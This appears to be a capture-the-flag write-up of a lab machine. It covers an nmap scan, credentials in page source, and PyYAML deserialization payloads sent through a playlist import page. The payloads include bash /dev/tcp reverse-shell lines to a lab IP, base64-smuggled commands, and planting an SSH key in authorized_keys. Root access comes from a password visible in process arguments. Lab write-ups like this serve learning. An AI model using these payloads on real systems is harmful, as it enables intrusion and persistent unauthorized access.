![1](1.png)
![2](2.png)

It's a boot2root machine so i need to first check things. start with nmap

# nmap
```sh
$nmap -p- -A -v 10.49.184.217
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-04 10:51 IST
NSE: Loaded 157 scripts for scanning.
NSE: Script Pre-scanning.
Initiating NSE at 10:51
Completed NSE at 10:51, 0.00s elapsed
Initiating NSE at 10:51
Completed NSE at 10:51, 0.00s elapsed
Initiating NSE at 10:51
Completed NSE at 10:51, 0.00s elapsed
Initiating Ping Scan at 10:51
Scanning 10.49.184.217 [2 ports]
Completed Ping Scan at 10:51, 0.04s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 10:51
Completed Parallel DNS resolution of 1 host. at 10:51, 2.03s elapsed
Initiating Connect Scan at 10:51
Scanning 10.49.184.217 [65535 ports]
Discovered open port 22/tcp on 10.49.184.217
Discovered open port 80/tcp on 10.49.184.217
Completed Connect Scan at 10:51, 14.04s elapsed (65535 total ports)
Initiating Service scan at 10:51
Scanning 2 services on 10.49.184.217
Completed Service scan at 10:51, 6.13s elapsed (2 services on 1 host)
NSE: Script scanning 10.49.184.217.
Initiating NSE at 10:51
Completed NSE at 10:52, 1.28s elapsed
Initiating NSE at 10:52
Completed NSE at 10:52, 0.16s elapsed
Initiating NSE at 10:52
Completed NSE at 10:52, 0.00s elapsed
Nmap scan report for 10.49.184.217
Host is up (0.038s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 97:62:bf:eb:d8:73:20:3a:a5:bc:a5:16:53:c4:02:24 (ECDSA)
|_  256 59:63:33:5a:20:cf:f1:6c:fd:c3:d2:92:48:fc:cf:c1 (ED25519)
80/tcp open  http    Gunicorn
|_http-server-header: gunicorn
| http-methods: 
|_  Supported Methods: OPTIONS HEAD GET
| http-title: Beach Bar // Sign in
|_Requested resource was /login
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

NSE: Script Post-scanning.
Initiating NSE at 10:52
Completed NSE at 10:52, 0.00s elapsed
Initiating NSE at 10:52
Completed NSE at 10:52, 0.00s elapsed
Initiating NSE at 10:52
Completed NSE at 10:52, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 24.28 seconds
```

# port 80
![3](3.png)
When check source code found creds.
![4](4.png)

After login got floor dashboard.
![5](5.png)

And found a export page and download default playlist.
![6](6.png)

and then import page.
![7](7.png)

Next, check all requests and found server is `guicorn`, so it's a python server.
![8](8.png)

While searching about python and yaml, i come accross this post: https://0d-amr.medium.com/from-yaml-to-rce-the-pyyaml-deserialization-story-4a7d1dfe4f43
This tells about pyyaml rce and also in details how they look, what to check and how to do it.
And uses
```sh
!!python/object/apply/system ["echo rce_success > rce_demo.txt"]
```

this to exploit. Let's work with it.
```sh
!!python/object/apply/system ["id"]
```
![10](10.png)

This didnt worked and i check in post later explain how it was change.
```sh
!!python/object/apply:system ["id"]
```
![9](9.png)

Next, let's change system for subprocess, os module was not found.
```sh
!!python/object/apply:subprocess.run ["id"]
```
and it got runned,
![11](11.png)

Next, get reverse shell.
```sh
!!python/object/apply:subprocess.run ["bash -c 'exec bash -i &>/dev/tcp/192.168.169.31/4444 <&1'"]
```
![12](12.png)

didn't get reverse shell. Next, while searching for more info come accross this : https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Deserialization/Python.md
```sh
!!python/object/new:subprocess.check_output [["ls","-asl"]]
```
![13](13.png)

Next, let put ssh key for user.
```sh
!!python/object/new:subprocess.check_output [["echo" ,"'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMzQ0e5rqRTC6tUelSOGIKo0xdxkevp7EbOc6oBEVUa2 eddsa-key-20260731'" ,">>" ,"home/bartender/.ssh/authorized_keys", "&&", "echo", "$?"]]
```
![14](14.png)

and upload my public key for ssh. But wasnt able to login, so next rever shell again.
```sh
!!python/object/new:subprocess.check_output [["nohup", "bash", "-c", "'exec", "bash", "-i",  "&>/dev/tcp/192.168.169.31/4444", "<&1'", ">", "/dev/null", "2>&", "&"]]
```
nothing is working.
So after checks 
![15](15.png)

This was able to run commands.
```sh
!!python/object/new:subprocess.check_output [["bash", "-c", "echo aWQ= | base64 -d | bash"]]
```
![16](16.png)


so base64 payload is `LWkgJj4vZGV2L3RjcC8xOTIuMTY4LjE2OS4zMS80NDQ0IDwmMQ==` which is `-i &>/dev/tcp/192.168.169.31/4444 <&1`.
But this still failed. So i went back to ssh key. 
And first check if .ssh folder exist this time.
![17](17.png)

This time we confirm folder not exist so i wasn't able to put key there, so let's try again putting it.
```sh
# check /home/bartender permissions and create .ssh folder in it.
bHMgLWFzbCAvaG9tZTsgbWtkaXIgL2hvbWUvYmFydGVuZGVyLy5zc2g7 => ls -asl /home; mkdir /home/bartender/.ssh;

# check if folder is created.
bHMgLWFzbCAvaG9tZS9iYXJ0ZW5kZXI= => ls -asl /home/bartender

# and upload public key to authorized_keys so can do ssh.
ZWNobyAnc3NoLWVkMjU1MTkgQUFBQUMzTnphQzFsWkRJMU5URTVBQUFBSU16UTBlNXJxUlRDNnRVZWxTT0dJS28weGR4a2V2cDdFYk9jNm9CRVZVYTIgZWR9tZS9iYXJ0ZW5kZXIvLnNzaC9hdXRob3JpemVkX2tleXM= => echo 'ssh-ed25519 AAAAC3NzaCc6oBEVUa2 eddsa-key-20260731' | tee /home/bartender/.ssh/authorized_keys
```

# user- bartender
![19](19.png)

And start checking for files.
![20](20.png)

```sh
bartender@tryhackme-2404:/opt/beach-bar/jukeboxd$ ls -asl
total 12
4 drwxr-xr-x 2 systemd-coredump ubuntu 4096 Jun 11 13:00 .
4 drwxr-xr-x 5 systemd-coredump ubuntu 4096 Jun 11 13:21 ..
4 -rw-r--r-- 1 systemd-coredump ubuntu  623 Jun 11 13:00 jukeboxd.py
bartender@tryhackme-2404:/opt/beach-bar/jukeboxd$ cat jukeboxd.py 
#!/usr/bin/env python3

import argparse
import time

NOW_PLAYING = [
    "Khruangbin - Maria Tambien",
    "Men I Trust - Show Me How",
    "Crumb - Locket",
    "Mac DeMarco - Chamber of Reflection",
]


def main():
    parser = argparse.ArgumentParser(description="Beach Bar jukebox streamer")
    parser.add_argument("--stream-pass", required=True, help="stream backend password")
    parser.add_argument("--bitrate", default="320k")
    args = parser.parse_args()

    i = 0
    while True:
        track = NOW_PLAYING[i % len(NOW_PLAYING)]
        i += 1
        time.sleep(30)


if __name__ == "__main__":
    main()
```

and while search process got a process which is running as root with a password.
![21](21.png)

and pass is `Sunsz2024!`.
And with this pass able to login.
![22](22.png)

and got root flag.

